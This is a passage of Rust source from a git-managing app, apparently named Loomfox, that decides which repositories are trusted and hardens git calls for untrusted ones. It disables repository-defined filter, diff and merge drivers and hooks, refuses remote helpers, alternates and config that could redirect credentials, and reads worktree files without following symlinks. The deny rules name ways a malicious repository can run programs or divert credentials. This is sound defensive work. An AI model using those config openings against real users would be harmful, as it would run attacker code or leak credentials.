    entry.split_once('\n').map_or(entry, |(key, _)| key)
}

fn parse_driver_overrides(listing: &str) -> Result<Vec<String>, String> {
    let mut names: Vec<(&str, String)> = Vec::new();
    for entry in listing.split('\0') {
        let key = entry_key(entry);
        let Some((section, rest)) = key.split_once('.') else { continue };
        let section = section.to_ascii_lowercase();
        let kind = match section.as_str() {
            "filter" => "filter",
            "diff" => "diff",
            "merge" => "merge",
            _ => continue,
        };
        // `section.name.variable`; a name may hold dots. Without a name it's a plain setting.
        let Some((name, _)) = rest.rsplit_once('.') else { continue };
        if name.is_empty() || name.contains('=') || name.chars().any(char::is_control) {
            return Err(format!("This repository's config has a {kind} driver Loomfox can't switch off."));
        }
        if !names.iter().any(|(k, n)| *k == kind && n == name) {
            names.push((kind, name.to_string()));
        }
    }
    let mut overrides = Vec::new();
    for (kind, name) in names {
        let settings: &[&str] = match kind {
            "filter" => &["clean=", "smudge=", "process=", "required=false"],
            "diff" => &["command=", "textconv="],
            _ => &["driver="],
        };
        for setting in settings {
            overrides.push("-c".to_string());
            overrides.push(format!("{kind}.{name}.{setting}"));
        }
    }
    Ok(overrides)
}

/// A checkout's top folder and its repository's shared `.git` folder (canonical), read from the
/// files without running git: the nearest `.git` folder up from `dir`, or a `.git` file's
/// `gitdir:` and that folder's `commondir`. A symlinked `.git` gives none.
pub fn locate(dir: &Path) -> Option<(PathBuf, PathBuf)> {
    for top in dir.ancestors() {
        let dot = top.join(".git");
        let Ok(meta) = std::fs::symlink_metadata(&dot) else { continue };
        if meta.is_dir() {
            return Some((top.to_path_buf(), dot.real_path().ok()?));
        }
        if !meta.is_file() {
            return None;
        }
        let gitdir = gitdir_file(&dot)?;
        let common = match std::fs::read_to_string(gitdir.join("commondir")) {
            Ok(text) => gitdir.join(text.trim()).real_path().ok()?,
            Err(_) => gitdir,
        };
        return Some((top.to_path_buf(), common));
    }
    None
}

/// The folder a `.git` file's `gitdir:` line points to, canonical.
pub fn gitdir_file(dot_git: &Path) -> Option<PathBuf> {
    let text = std::fs::read_to_string(dot_git).ok()?;
    let target = text.lines().next()?.strip_prefix("gitdir: ")?.trim();
    dot_git.parent()?.join(target).real_path().ok()
}

/// Whether `dir`'s repository may run its own hooks and filters when the user starts, commits or
/// merges a task: only one recorded as trusted ([`trust`]): one Loomfox made, or one the user
/// allowed (ticked when cloning or adding it, or later from the project's menu). Never decided
/// from the folder layout. Untrusted repositories still get git, with those switched off.
pub fn trusted(dir: &Path) -> bool {
    let Some((_, common)) = locate(dir) else { return false };
    trust_key(&common).is_some_and(|key| read_trusted().contains(&key))
}

/// Marks `dir`'s repository trusted, in the app's own state (never the company folder), by its
/// [`Key`]: a repository put in its place later isn't trusted. Returns the repository's top
/// folder.
pub fn trust(dir: &Path) -> Result<PathBuf, String> {
    let (_, common) = locate(dir).ok_or_else(|| format!("{} isn't a git repository.", dir.display()))?;
    let key = trust_key(&common).ok_or_else(|| untrustable(&common))?;
    let top = common.parent().map(Path::to_path_buf).unwrap_or_default();
    let mut keys = read_trusted();
    if !keys.contains(&key) {
        keys.push(key);
        write_trusted(&keys)?;
    }
    Ok(top)
}

/// Which repository `dir` is, as trust records it ([`Key`]), so a different repository put in
/// the same place reads as another one.
pub fn repo_identity(dir: &Path) -> Option<String> {
    let (_, common) = locate(dir)?;
    trust_key(&common).map(|key| match &key.born {
        Some(born) => format!("{}#{}#{born}", key.path, key.inode),
        None => format!("{}#{}", key.path, key.inode),
    })
}

/// The folder [`trust`] says it trusts for `dir`: the one its common git folder is in, as it
/// is on disk (a worktree's main repository, not the worktree).
pub fn trusted_top(dir: &Path) -> Option<PathBuf> {
    let (_, common) = locate(dir)?;
    common.parent().map(Path::to_path_buf)
}

/// Takes back [`trust`]: `dir`'s repository runs with its hooks and filters off again.
pub fn untrust(dir: &Path) -> Result<(), String> {
    let (_, common) = locate(dir).ok_or_else(|| format!("{} isn't a git repository.", dir.display()))?;
    let Some(key) = trust_key(&common) else { return Ok(()) };
    let keys = read_trusted();
    if keys.contains(&key) {
        let kept: Vec<Key> = keys.into_iter().filter(|kept| *kept != key).collect();
        write_trusted(&kept)?;
    }
    Ok(())
}

/// Drops trusted repositories whose folder is gone (a project removed or moved to the Trash).
/// Returns how many. It only keeps the file from growing stale: what keeps a new repository in
/// the same place from being trusted is the [`Key`], whatever this finds.
pub fn prune_trusted() -> usize {
    let keys = read_trusted();
    let kept: Vec<Key> = keys.iter().filter(|key| Path::new(&key.path).join(".git").exists()).cloned().collect();
    let dropped = keys.len() - kept.len();
    if dropped > 0 && write_trusted(&kept).is_err() {
        return 0;
    }
    dropped
}

fn write_trusted(keys: &[Key]) -> Result<(), String> {
    let file = trust_file().ok_or("No folder for Loomfox's settings: set HOME.")?;
    let mut text = String::new();
    for key in keys {
        text.push_str(&format!("[[repo]]\npath = {}\ninode = {}\n", toml::Value::String(key.path.clone()), key.inode));
        if let Some(born) = &key.born {
            text.push_str(&format!("born = {}\n", toml::Value::String(born.clone())));
        }
        text.push('\n');
    }
    if let Some(parent) = file.parent() {
        std::fs::create_dir_all(parent).map_err(|error| error.to_string())?;
    }
    crate::write_atomic(&file, text.as_bytes()).map_err(|error| error.to_string())
}

/// Which repository a `.git` folder is, for trust and Land on main: its canonical top folder and
/// the folder's number on disk. Where the file system gives a freed number to the next folder
/// made (Linux: ext4 did so 32 times in 50 when a repository was deleted and made again in the
/// same place), also when the `.git` folder was made, so the new repository is another one.
/// macOS (APFS) and Windows (NTFS) never reuse it, so their keys stay as they were and nobody
/// there is asked again. A trusted Linux repository recorded without a time isn't carried over:
/// it is asked about once more.
#[derive(Clone, Debug, PartialEq, Eq)]
struct Key {
    path: String,
    inode: i64,
    born: Option<String>,
}

fn trust_key(common: &Path) -> Option<Key> {
    let inode = crate::platform::file_id(common)?;
    let top = common.parent()?;
    let born = if REUSES_FOLDER_NUMBERS { Some(born(common)?) } else { None };
    Some(Key { path: top.to_string_lossy().into_owned(), inode, born })
}

/// Whether this system's file systems give a deleted folder's number to a new one.
const REUSES_FOLDER_NUMBERS: bool = !cfg!(any(target_os = "macos", windows));

/// What tells `folder` from one made later with its number: when it was made, to the
/// nanosecond, else (a file system that doesn't say) its inode's generation, which ext2/3/4,
/// XFS and btrfs change whenever they give a number out again ("gen:N"). None when neither is
/// known (NFS, some file systems): such a repository is never trusted, as the number alone
/// can't tell it from one put in its place.
fn born(folder: &Path) -> Option<String> {
    let made = std::fs::symlink_metadata(folder).ok().and_then(|meta| meta.created().ok());
    match made.and_then(|made| made.duration_since(std::time::UNIX_EPOCH).ok()) {
        Some(since) => Some(format!("{}.{:09}", since.as_secs(), since.subsec_nanos())),
        None => generation(folder).map(|generation| format!("gen:{generation}")),
    }
}

/// `folder`'s inode generation (`FS_IOC_GETVERSION`), on Linux.
#[cfg(target_os = "linux")]
fn generation(folder: &Path) -> Option<u64> {
    use std::os::unix::fs::OpenOptionsExt;
    use std::os::unix::io::AsRawFd;
    let dir = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_DIRECTORY | libc::O_NOFOLLOW)
        .open(folder)
        .ok()?;
    let mut generation: libc::c_long = 0;
    // SAFETY: `dir` stays open for the whole call, so its fd is valid; FS_IOC_GETVERSION writes
    // at most one `long` through the pointer, and `&mut generation` is a valid, aligned,
    // writable out-pointer to a `c_long` that outlives the call.
    let done = unsafe { libc::ioctl(dir.as_raw_fd(), libc::FS_IOC_GETVERSION as _, &mut generation) };
    (done == 0).then(|| told_generation(generation as u64)).flatten()
}

/// A generation the file system gave, or none for 0: a file system that answers the ioctl but
/// keeps no generations says 0 for every folder, so a repository made again in the same place
/// would match its "gen:0". That is refused, as when there is no generation at all.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn told_generation(generation: u64) -> Option<u64> {
    (generation != 0).then_some(generation)
}

#[cfg(not(target_os = "linux"))]
fn generation(_folder: &Path) -> Option<u64> {
    None
}

/// Why a repository's [`Key`] couldn't be read, in words.
pub(crate) fn untrustable(common: &Path) -> String {
    if crate::platform::file_id(common).is_some() && REUSES_FOLDER_NUMBERS {
        "Loomfox can't tell this repository from one put in its place, so its hooks stay off.".into()
    } else {
        "Couldn't read the repository's .git folder.".into()
    }
}

fn read_trusted() -> Vec<Key> {
    let Some(text) = trust_file().and_then(|file| std::fs::read_to_string(file).ok()) else { return Vec::new() };
    let table: toml::Table = text.parse().unwrap_or_default();
    let repos = table.get("repo").and_then(|repos| repos.as_array()).cloned().unwrap_or_default();
    repos
        .iter()
        .filter_map(|repo| {
            Some(Key {
                path: repo.get("path")?.as_str()?.to_string(),
                inode: repo.get("inode")?.as_integer()?,
                born: repo.get("born").and_then(|born| born.as_str()).map(str::to_string),
            })
        })
        .collect()
}

thread_local! {
    static TRUST_FILE_HERE: std::cell::RefCell<Option<PathBuf>> = const { std::cell::RefCell::new(None) };
}

/// Keeps trust in `file` for calls on this thread: other crates' tests, never the user's file.
pub fn use_trust_file_on_this_thread(file: PathBuf) {
    TRUST_FILE_HERE.with(|here| *here.borrow_mut() = Some(file));
}

/// `trusted-repos.toml` in `LOOMFOX_STATE_DIR`, else `~/Library/Application Support/Loomfox`
/// (the app's own folder, shared by the CLI).
fn trust_file() -> Option<PathBuf> {
    if let Some(file) = TRUST_FILE_HERE.with(|file| file.borrow().clone()) {
        return Some(file);
    }
    #[cfg(test)]
    {
        return Some(tests::TRUST_FILE.with(Clone::clone));
    }
    #[allow(unreachable_code)]
    let dir = std::env::var_os("LOOMFOX_STATE_DIR")
        .filter(|dir| !dir.is_empty())
        .map(PathBuf::from)
        .or_else(crate::platform::state_dir)?;
    Some(dir.join("trusted-repos.toml"))
}

/// `name` in the app's own state folder, next to the trusted repositories: never the company
/// folder, so nothing an agent can write decides what Loomfox runs.
pub(crate) fn state_file(name: &str) -> Option<PathBuf> {
    trust_file().map(|file| file.with_file_name(name))
}

/// Whether git ignores `path` (relative to `dir`) there: `git check-ignore`. A tracked file
/// isn't ignored.
pub fn ignored(dir: &Path, path: &str) -> bool {
    git_output(dir, &["check-ignore", "-q", "--", path]).is_ok_and(|(ok, _, _)| ok)
}

/// Runs git in `dir` and returns stdout, or stderr (trimmed) as the error.
fn git(dir: &Path, args: &[&str]) -> Result<String, String> {
    run(dir, args, Hooks::Off)
}

/// Like [`git`], with the repository's hooks, for what the user started.
fn git_user(dir: &Path, args: &[&str]) -> Result<String, String> {
    run(dir, args, Hooks::User)
}

fn run(dir: &Path, args: &[&str], hooks: Hooks) -> Result<String, String> {
    let output = command(Some(dir), args, hooks)?.output().map_err(|error| format!("could not run git: {error}"))?;
    if output.status.success() {
        Ok(String::from_utf8_lossy(&output.stdout).into_owned())
    } else {
        let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
        Err(if stderr.is_empty() { format!("git {} failed", args.join(" ")) } else { stderr })
    }
}

/// The URL of `repo`'s `origin` remote, if it has one.
pub fn origin_url(repo: &Path) -> Option<String> {
    git(repo, &["remote", "get-url", "origin"]).ok().map(|url| url.trim().to_string()).filter(|url| !url.is_empty())
}

/// Pure syntactic pre-check for [`check_plain_branch`]: non-empty, no leading `-`, no `:` or `+`,
/// no `..`, and no whitespace.
pub(crate) fn is_plain_branch_syntax(name: &str) -> bool {
    !name.trim().is_empty()
        && !name.starts_with('-')
        && !name.bytes().any(|b| b == b':' || b == b'+')
        && !name.as_bytes().windows(2).any(|w| w == b"..")
        && !name.chars().any(char::is_whitespace)
}

/// Checks that `name` is a plain branch name, safe to put in a refspec on a command line: what
/// `git check-ref-format --branch` takes, and none of a leading `-` (an option), `:` or `+`
/// (another ref, or a forced update), whitespace or `..`. A task file (which an agent can write)
/// names its branch and base, so neither is trusted as given.
pub fn check_plain_branch(repo: &Path, name: &str) -> Result<(), String> {
    if !is_plain_branch_syntax(name) {
        return Err(format!("\"{name}\" isn't a plain branch name, so Loomfox won't pass it to git."));
    }
    check_branch_name(repo, name)
}

/// Pushes `branch` from the worktree `dir` to `origin` as the same branch there, tracking it:
/// `git push -u --end-of-options origin refs/heads/B:refs/heads/B`, never forced. Refuses a
/// name that isn't [`check_plain_branch`], and a worktree that has another branch checked out.
/// The user's own credentials; in a trusted repository its pre-push hook too (in one that
/// isn't, no hooks and the hardened config, as for every call).
pub fn push_branch(dir: &Path, branch: &str) -> Result<(), String> {
    check_plain_branch(dir, branch)?;
    let here = current_branch(dir);
    if here.as_deref() != Some(branch) {
        return Err(format!(
            "The task's folder has {} checked out, not its branch {branch}, so nothing was pushed.",
            here.unwrap_or_else(|| "no branch".into())
        ));
    }
    let refspec = format!("refs/heads/{branch}:refs/heads/{branch}");
    if !push_refspec(dir, &refspec, true, None)? {
        return Ok(());
    }
    // Pushed to the URL, not the remote: the branch tracks origin's copy as `push -u` would.
    let head = git(dir, &["rev-parse", "--verify", &format!("refs/heads/{branch}^{{commit}}")])?;
    git(dir, &["update-ref", &format!("refs/remotes/origin/{branch}"), head.trim()])?;
    git(dir, &["config", &format!("branch.{branch}.remote"), "origin"])?;
    git(dir, &["config", &format!("branch.{branch}.merge"), &format!("refs/heads/{branch}")])?;
    Ok(())
}

/// Pushes exactly `commit` (a full id) to origin's `branch`, whatever `branch` points at here
/// now, as [`push_branch`] reaches origin. Origin's copy here then reads `commit`.
/// With `lease` (a full id): only while origin's `branch` is exactly that commit
/// (`--force-with-lease`), whatever this repository's copy of origin says.
pub fn push_commit(dir: &Path, commit: &str, branch: &str, lease: Option<&str>) -> Result<(), String> {
    check_plain_branch(dir, branch)?;
    let full = |id: &str| id.len() >= 40 && id.chars().all(|c| c.is_ascii_hexdigit());
    if !full(commit) {
        return Err(format!("{commit} isn't a full commit id."));
    }
    let lease = match lease {
        Some(id) if !full(id) => return Err(format!("{id} isn't a full commit id.")),
        Some(id) => Some(format!("--force-with-lease=refs/heads/{branch}:{id}")),
        None => None,
    };
    push_refspec(dir, &format!("{commit}:refs/heads/{branch}"), false, lease.as_deref())?;
    git(dir, &["update-ref", &format!("refs/remotes/origin/{branch}"), commit])?;
    Ok(())
}

/// `git push origin <refspec>` as [`push_branch`] does it (`upstream`: with `-u`). Ok(true) when
/// it went to origin's URL directly, so tracking is the caller's to set.
fn push_refspec(dir: &Path, refspec: &str, upstream: bool, lease: Option<&str>) -> Result<bool, String> {
    refuse_alternates(dir)?;
    // Origin's own git-receive-pack, never a program the repository's config names.
    let mut fixed = vec!["--receive-pack=git-receive-pack"];
    fixed.extend(lease);
    let by_name = |extra: &[&str]| {
        let mut args = vec!["push"];
        if upstream {
            args.push("-u");
        }
        args.extend_from_slice(&fixed);
        args.extend_from_slice(extra);
        args.extend_from_slice(&["--end-of-options", "origin", refspec]);
        git_user(dir, &args).map(|_| ())
    };
    if trusted(dir) {
        return by_name(&[]).map(|_| false);
    }
    let Some(url) = github_destination(dir) else {
        // As before: by name, with no credential helper.
        return by_name(&[]).map(|_| false).map_err(|error| format!("{error}\n{REDIRECTS_CREDENTIALS}"));
    };
    let helpers = Credentials::User(user_remote(&url));
    let mut args = vec!["push"];
    args.extend_from_slice(&fixed);
    args.extend_from_slice(&["--end-of-options", &url, refspec]);
    let output = command_with(Some(dir), &args, Hooks::User, Some(helpers))?
        .output()
        .map_err(|error| format!("could not run git: {error}"))?;
    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
        return Err(if stderr.is_empty() { "git push failed".into() } else { stderr });
    }
    Ok(true)
}

/// Refuses, in a repository that isn't trusted, when its config picks a remote helper or
/// transport, or when it borrows objects from elsewhere
/// (`objects/info/alternates`, `http-alternates`): with them a fetch or push runs
/// `core.alternateRefsCommand`, a program its config can name.
fn refuse_alternates(dir: &Path) -> Result<(), String> {
    if trusted(dir) {
        return Ok(());
    }
    // A remote helper (`remote.*.vcs`) or a transport its config allows: refused outright, on
    // top of GIT_ALLOW_PROTOCOL, which already wins over them.
    let (_, keys, _) = git_output(dir, &["config", "--show-scope", "--name-only", "--get-regexp", r"^(protocol\..*|remote\..*\.vcs)$"])?;
    // Loomfox's own `-c` settings show as the command scope.
    let found = keys.lines().filter_map(|line| line.split_once('\t')).find(|(scope, _)| *scope != "command");
    if let Some((_, key)) = found {
        return Err(format!("This repository's settings choose how git reaches its remote ({key}), so Loomfox won't fetch or push here until you trust it."));
    }
    let common = git(dir, &["rev-parse", "--git-common-dir"])?;
    let info = dir.join(common.trim()).join("objects/info");
    for name in ["alternates", "http-alternates"] {
        if std::fs::symlink_metadata(info.join(name)).is_ok_and(|meta| meta.len() > 0 || !meta.is_file()) {
            return Err(format!(
                "This repository borrows objects from elsewhere ({name}), so Loomfox won't fetch or push here until you trust it."
            ));
        }
    }
    Ok(())
}

/// For a repository that isn't trusted, where origin is on github.com and nothing of its own
/// could send credentials elsewhere: origin's URL as Loomfox writes it
/// (`https://github.com/o/n.git`, or `git@github.com:o/n.git` over SSH), rebuilt from the owner
/// and name, to push or fetch with the user's credential helpers. None when origin's fetch and
/// push URLs (as git resolves them) aren't both the same github.com repository over HTTPS or
/// SSH, when it keeps remotes in the old `remotes/` or `branches/` files (outside its config),
/// or when its settings change where credentials go ([`keeps_credentials_where_they_go`]).
fn github_destination(dir: &Path) -> Option<String> {
    let common = git(dir, &["rev-parse", "--git-common-dir"]).ok()?;
    let common = dir.join(common.trim());
    // Old-style remotes could send a push elsewhere. Debian and Ubuntu's `git init` template
    // leaves an empty `branches/` folder, so only an empty plain folder is let through.
    if ["remotes", "branches"].iter().any(|old| !absent_or_empty_dir(&common.join(old))) {
        return None;
    }
    if !keeps_credentials_where_they_go(dir) {
        return None;
    }
    let fetch = github_url(git(dir, &["remote", "get-url", "origin"]).ok()?.trim())?;
    let push = github_url(git(dir, &["remote", "get-url", "--push", "origin"]).ok()?.trim())?;
    (fetch == push).then_some(push)
}

fn absent_or_empty_dir(path: &Path) -> bool {
    match std::fs::symlink_metadata(path) {
        Err(_) => true,
        Ok(meta) => meta.is_dir() && std::fs::read_dir(path).is_ok_and(|mut entries| entries.next().is_none()),
    }
}

/// A github.com repository URL over HTTPS or SSH (`https://github.com/o/n`,
/// `ssh://git@github.com/o/n`, `git@github.com:o/n`), rewritten from its owner and name alone:
/// `https://github.com/o/n.git` or `git@github.com:o/n.git`. None for anything else, plain
/// http included.
fn github_url(url: &str) -> Option<String> {
    let slug = crate::pr::github_repo(url)?;
    Some(if url.trim().starts_with("https://") { format!("https://github.com/{slug}.git") } else { format!("git@github.com:{slug}.git") })
}

/// Git's config overrides as environment for a program that runs git itself (`gh`): no system
/// config, every hardened override as `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_n`/`GIT_CONFIG_VALUE_n`
/// (no hooks, no signing or credential programs), and for `repo`, when it isn't trusted, the
/// overrides [`command`] adds there, with `GIT_ATTR_SOURCE` at the empty tree.
pub fn hardened_env(repo: Option<&Path>) -> Vec<(String, String)> {
    let mut args: Vec<String> = HARDENED.iter().chain(NOT_CLONE.iter()).chain(NO_HELPER.iter()).chain(BACKGROUND.iter()).map(|arg| arg.to_string()).collect();
    let mut env: Vec<(String, String)> = [
        ("GIT_CONFIG_NOSYSTEM", "1"),
        ("GIT_NO_LAZY_FETCH", "1"),
        ("GIT_NO_REPLACE_OBJECTS", "1"),
        ("GIT_GRAFT_FILE", if cfg!(windows) { "NUL" } else { "/dev/null" }),
    ]
    .into_iter()
    .map(|(key, value)| (key.to_string(), value.to_string()))
    .collect();
    if let Some(repo) = repo.filter(|repo| locate(repo).is_some() && !trusted(repo))
        && let Ok((overrides, tree)) = untrusted_overrides(repo, true, git_version())
    {
        args.extend(overrides.into_iter().filter(|arg| !arg.starts_with("--attr-source")));
        env.push(("GIT_ATTR_SOURCE".into(), tree.into()));
    }
    let pairs: Vec<(&str, &str)> = args
        .chunks(2)
        .filter(|pair| pair.len() == 2 && pair[0] == "-c")
        .filter_map(|pair| pair[1].split_once('='))
        .collect();
    env.push(("GIT_CONFIG_COUNT".into(), pairs.len().to_string()));
    for (ix, (key, value)) in pairs.into_iter().enumerate() {
        env.push((format!("GIT_CONFIG_KEY_{ix}"), key.to_string()));
        env.push((format!("GIT_CONFIG_VALUE_{ix}"), value.to_string()));
    }
    env
}

/// The worktrees of the repository at `repo`, the main checkout first.
pub fn list_worktrees(repo: &Path) -> Result<Vec<GitWorktree>, String> {
    git(repo, &["worktree", "list", "--porcelain"]).map(|text| parse_worktree_list(&text))
}

pub fn status(worktree: &Path) -> Result<GitStatus, String> {
    git(worktree, &["status", "--porcelain=v1", "-b"]).map(|text| parse_status(&text))
}

/// The branch checked out at `repo`, if any.
pub fn current_branch(repo: &Path) -> Option<String> {
    let branch = git(repo, &["rev-parse", "--abbrev-ref", "HEAD"]).ok()?.trim().to_string();
    (!branch.is_empty() && branch != "HEAD").then_some(branch)
}

/// The branch checked out at `repo`: None on a detached HEAD, an error when git couldn't say
/// (unlike [`current_branch`], which reads both as None).
pub fn head_branch(repo: &Path) -> Result<Option<String>, String> {
    let (ok, stdout, stderr) = git_output(repo, &["symbolic-ref", "-q", "--short", "HEAD"])?;
    match (ok, stdout.trim()) {
        (true, name) if !name.is_empty() => Ok(Some(name.to_string())),
        // `-q` on a detached HEAD: exit 1 and nothing said.
        (false, _) if stderr.is_empty() && has_ref(repo, "HEAD") => Ok(None),
        _ => Err(if stderr.is_empty() { "git couldn't read HEAD".into() } else { stderr }),
    }
}

/// HEAD's full commit id at `dir`.
pub fn head(dir: &Path) -> Option<String> {
    commit_of(dir, "HEAD")
}

/// The tree `rev` (a commit) holds.
pub fn tree_of(dir: &Path, rev: &str) -> Result<String, String> {
    Ok(git(dir, &["rev-parse", "--verify", &format!("{rev}^{{tree}}")])?.trim().to_string())
}

/// How long one git call of [`work_tree_id`] may run before it is killed.
const WORK_TREE_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(120);

/// What a working-tree path is, looked up inside the worktree without following any link.
enum Beneath {
    /// Not there, or behind a link or a file in place of one of its folders: git reads that
    /// path as deleted too.
    Missing,
    Dir,
    /// A link, with its target's bytes.
    Link(Vec<u8>),
    /// A file, opened to read, and whether it is executable (from the opened file itself).
    File(std::fs::File, bool),
}

/// `rel` (a path git listed, `/`-separated) under `root`, each folder on the way opened without
/// following a link (`O_NOFOLLOW`, one part at a time from `root`), so a folder swapped for a
/// link to somewhere outside the worktree is never read through, before or while it is read.
/// The file's kind and mode come from what was opened, not from a second look at the name.
#[cfg(unix)]
fn beneath(root: &Path, rel: &str) -> Result<Beneath, String> {
    use std::ffi::CString;
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    use std::os::unix::ffi::OsStrExt;
    let shown = || root.join(rel).display().to_string();
    let fail = |error: std::io::Error| format!("{}: {error}", shown());
    let name = |part: &str| CString::new(part).map_err(|_| format!("{}: a name with a NUL byte", shown()));
    // The worktree itself is where it is (its own path may pass through links, as /tmp does).
    let root = CString::new(root.as_os_str().as_bytes()).map_err(|_| format!("{}: a name with a NUL byte", root.display()))?;
    // SAFETY: a NUL-terminated path; the descriptor returned is checked, then owned.
    let fd = unsafe { libc::open(root.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY | libc::O_CLOEXEC) };
    if fd < 0 {
        return Err(fail(std::io::Error::last_os_error()));
    }
    // SAFETY: `fd` was just opened and nothing else owns it.
    let mut folder = unsafe { OwnedFd::from_raw_fd(fd) };
    let parts: Vec<&str> = rel.trim_end_matches('/').split('/').filter(|part| !part.is_empty()).collect();
    let Some((last, folders)) = parts.split_last() else { return Ok(Beneath::Dir) };
    if parts.iter().any(|part| *part == "." || *part == "..") {
        return Err(format!("{}: not a plain path", shown()));
    }
    for part in folders {
        let part = name(part)?;
        // SAFETY: a valid descriptor and a NUL-terminated name; the result is checked, then owned.
        let fd = unsafe {
            libc::openat(folder.as_raw_fd(), part.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW | libc::O_CLOEXEC)
        };
        if fd < 0 {
            let error = std::io::Error::last_os_error();
            return match error.raw_os_error() {
                // Gone, a link (ELOOP) or not a folder (ENOTDIR): its files aren't there.
                Some(libc::ENOENT | libc::ELOOP | libc::ENOTDIR) => Ok(Beneath::Missing),
                _ => Err(fail(error)),
            };
        }
        // SAFETY: as above.
        folder = unsafe { OwnedFd::from_raw_fd(fd) };
    }
    let last = name(last)?;
    // SAFETY: an all-zero `stat` is a valid value for fstatat to fill in.
    let mut stat: libc::stat = unsafe { std::mem::zeroed() };
    // SAFETY: a valid descriptor, a NUL-terminated name and a `stat` to write.
    if unsafe { libc::fstatat(folder.as_raw_fd(), last.as_ptr(), &mut stat, libc::AT_SYMLINK_NOFOLLOW) } != 0 {
        let error = std::io::Error::last_os_error();
        return match error.raw_os_error() {
            Some(libc::ENOENT | libc::ENOTDIR) => Ok(Beneath::Missing),
            _ => Err(fail(error)),
        };
    }
    match stat.st_mode & libc::S_IFMT {
        libc::S_IFDIR => Ok(Beneath::Dir),
        libc::S_IFLNK => {
            let mut target = vec![0u8; 4096];
            loop {
                // SAFETY: a valid descriptor and name, and a buffer of `target.len()` bytes.
                let read = unsafe { libc::readlinkat(folder.as_raw_fd(), last.as_ptr(), target.as_mut_ptr().cast(), target.len()) };
                if read < 0 {
                    return Err(fail(std::io::Error::last_os_error()));
                }
                let read = read as usize;
                if read < target.len() {
                    target.truncate(read);
                    return Ok(Beneath::Link(target));
                }
                target.resize(target.len() * 2, 0);
            }
        },
        libc::S_IFREG => {
            // SAFETY: a valid descriptor and a NUL-terminated name; the result is checked, then owned.
            let fd = unsafe {
                libc::openat(folder.as_raw_fd(), last.as_ptr(), libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC)
            };
            if fd < 0 {
                return Err(fail(std::io::Error::last_os_error()));
            }
            // SAFETY: as above.
            let file = std::fs::File::from(unsafe { OwnedFd::from_raw_fd(fd) });
            // Looked at again through what was opened: swapped since, it is refused.
            let meta = file.metadata().map_err(fail)?;
            if !meta.is_file() {
                return Err(format!("{} isn't a file.", shown()));
            }
            Ok(Beneath::File(file, crate::platform::runnable(&meta)))
        },
        _ => Err(format!("{} isn't a file, folder or link.", shown())),
    }
}

/// [`beneath`] where there is no `openat`: each folder on the way is looked at without
/// following it, and the file is checked again once it is open.
#[cfg(not(unix))]
fn beneath(root: &Path, rel: &str) -> Result<Beneath, String> {
    let shown = || root.join(rel).display().to_string();
    let fail = |error: std::io::Error| format!("{}: {error}", shown());
    let parts: Vec<&str> = rel.trim_end_matches('/').split('/').filter(|part| !part.is_empty()).collect();
    let Some((last, folders)) = parts.split_last() else { return Ok(Beneath::Dir) };
    if parts.iter().any(|part| *part == "." || *part == "..") {
        return Err(format!("{}: not a plain path", shown()));
    }
    let mut at = root.to_path_buf();
    for part in folders {
        at.push(part);
        match std::fs::symlink_metadata(&at) {
            Ok(meta) if meta.is_dir() && !meta.file_type().is_symlink() => {},
            Ok(_) => return Ok(Beneath::Missing),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(Beneath::Missing),
            Err(error) => return Err(fail(error)),
        }
    }
    at.push(last);
    let meta = match std::fs::symlink_metadata(&at) {
        Ok(meta) => meta,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(Beneath::Missing),
        Err(error) => return Err(fail(error)),
    };
    if meta.file_type().is_symlink() {
        let target = std::fs::read_link(&at).map_err(fail)?;
        return Ok(Beneath::Link(target.as_os_str().as_encoded_bytes().to_vec()));
    }
    if meta.is_dir() {
        return Ok(Beneath::Dir);
    }
    if !meta.is_file() {
        return Err(format!("{} isn't a file, folder or link.", shown()));
    }
    let file = std::fs::File::open(&at).map_err(fail)?;
    let opened = file.metadata().map_err(fail)?;
    // Each folder on the way, again: one swapped for a link while it opened is refused.
    let mut again = root.to_path_buf();
    for part in folders {
        again.push(part);
        if !std::fs::symlink_metadata(&again).is_ok_and(|meta| meta.is_dir() && !meta.file_type().is_symlink()) {
            return Err(format!("{} moved while it was read.", shown()));
        }
    }
    if !opened.is_file() || !std::fs::symlink_metadata(&at).is_ok_and(|meta| meta.is_file()) {
        return Err(format!("{} isn't a file.", shown()));
    }
    let exec = crate::platform::runnable(&opened);
    Ok(Beneath::File(file, exec))
}

/// The id of the tree `dir`'s working tree would commit as now: its tracked files as they are
/// on disk and its untracked ones that aren't ignored (contents, modes and symlink targets
/// alike), each submodule and nested repository at its HEAD. Built in a throwaway copy of its
/// index, so the real index is untouched. No `git add`: git only lists paths (hardened
/// `status`, `ls-files`); their bytes are hashed with filters off, and the copy is updated
/// with `update-index --index-info`, so no filter, driver, hook or submodule of the repository
/// runs. Any path that can't be read is an error, never skipped.
pub fn work_tree_id(dir: &Path) -> Result<String, String> {
    let index = git(dir, &["rev-parse", "--path-format=absolute", "--git-path", "index"])?.trim().to_string();
    let scratch = tempfile::Builder::new().prefix("loomfox-index").tempdir().map_err(|error| format!("no scratch folder: {error}"))?;
    let copy = scratch.path().join("index");
    // A copy keeps git's record of each file's size and time, so status reads only changed
    // files again (and any whose record it can't trust). It keeps the index's own time too, which
    // tells git which records it can't trust (a file changed in the second the index was
    // written): Linux's copy gives the copy a new time, and status would then take such a file
    // from its record where `git add` reads it again.
    if Path::new(&index).is_file() {
        std::fs::copy(&index, &copy).map_err(|error| format!("{index}: {error}"))?;
        let written = std::fs::metadata(&index).and_then(|meta| meta.modified()).map_err(|error| format!("{index}: {error}"))?;
        std::fs::File::options()
            .write(true)
            .open(&copy)
            .and_then(|file| file.set_modified(written))
            .map_err(|error| format!("{index}: {error}"))?;
    }
    // Every call reads its input from a file and writes to files, so no pipe can fill up and
    // stall it, and one that runs too long is killed.
    let call = |args: &[&str], input: Option<std::fs::File>| -> Result<String, String> {
        let out = tempfile::tempfile().map_err(|error| format!("no scratch file: {error}"))?;
